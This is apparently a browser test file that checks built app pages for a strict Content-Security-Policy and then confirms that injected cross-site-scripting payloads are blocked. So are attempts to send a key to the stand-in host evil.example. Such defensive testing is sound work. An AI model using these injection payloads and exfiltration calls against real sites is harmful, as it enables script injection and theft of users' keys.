# #47: every built page carries a Content-Security-Policy, so HTML that slips past esc() cannot run a script or send the
# notebook's key anywhere: only the page's own script (by hash) runs, and it talks only to the listed places.
import base64, hashlib, re
from harness import page, ok, done
import testcsp
testcsp.strict = True   # the published policy as it is: the app itself must not need eval

def read(name): return open("../build/" + name, encoding="utf8").read()
def policy(html):
    m = re.findall(r'<meta http-equiv="Content-Security-Policy" content="([^"]*)">', html)
    if len(m) != 1: return {}
    return {d.split()[0]: d.split()[1:] for d in m[0].split(";") if d.strip()}

for name in ("stage_full.html", "site_full.html", "demo_full.html", "beta_full.html"):
    html = read(name); p = policy(html)
    ok(bool(p), name + ": one policy")
    if not p: continue
    ok(html.index("Content-Security-Policy") < html.index("<style"), name + ": the policy comes before anything it governs")
    scripts = re.findall(r"<script>(.*?)</script>", html, re.S)
    sha = "'sha256-%s'" % base64.b64encode(hashlib.sha256(scripts[0].encode()).digest()).decode()
    ok(len(scripts) == 1 and sha in p.get("script-src", []), name + ": the script's own hash")
    ok(not {"'unsafe-inline'", "'unsafe-eval'", "*", "https:"} & set(p.get("script-src", [])), name + ": nothing else may run")
    ok(p.get("default-src") == ["'none'"] and p.get("base-uri") == ["'none'"] and p.get("form-action") == ["'none'"], name + ": closed by default")
    con = p.get("connect-src", [])
    ok(not {"*", "https:"} & set(con), name + ": no open connect-src")
    ok(("https://example-project.supabase.co" in con) == (name == "beta_full.html"), name + ": only the beta talks to Supabase: %s" % con)

SEE = "window.csp=[];addEventListener('securitypolicyviolation',e=>csp.push(e.violatedDirective+' '+e.blockedURI))"
with page(init=SEE) as pg:
    for v in ("today", "upcoming", "all", "clients", "proj", "notes", "content", "journal", "habits", "money", "focus", "week", "settings"):
        pg.tab(v)
    ok(pg.evaluate("csp") == [], "the app's own screens break no rule: %s" % pg.evaluate("csp"))
    pg.csp_expected = True   # from here on the refusals are the point; anywhere else the harness fails a test on one
    out = []
    pg.context.route("https://evil.example/**", lambda r: (out.append(r.request.url), r.fulfill(status=200, body="x", headers={"access-control-allow-origin": "*"})))
    pg.evaluate("""()=>{const d=document.createElement('div');document.body.appendChild(d);
      d.innerHTML='<img src="data:image/png;base64,x" onerror="window.pwn1=1"><a id="jsl" href="javascript:window.pwn2=1">x</a>';
      document.getElementById('jsl').click();
      const s=document.createElement('script');s.textContent='window.pwn3=1';d.appendChild(s);
      const i=new Image();i.src='https://evil.example/pixel?k=1';d.appendChild(i)}""")
    sent = pg.evaluate("fetch('https://evil.example/?k=1').then(()=>'sent',()=>'blocked')")
    pg.wait_for_timeout(300)
    ok(pg.evaluate("[window.pwn1,window.pwn2,window.pwn3].every(x=>x===undefined)"), "injected handlers, links and scripts do not run")
    ok(sent == "blocked" and out == [], "nothing leaves for a place that is not listed: %s" % out)

done()
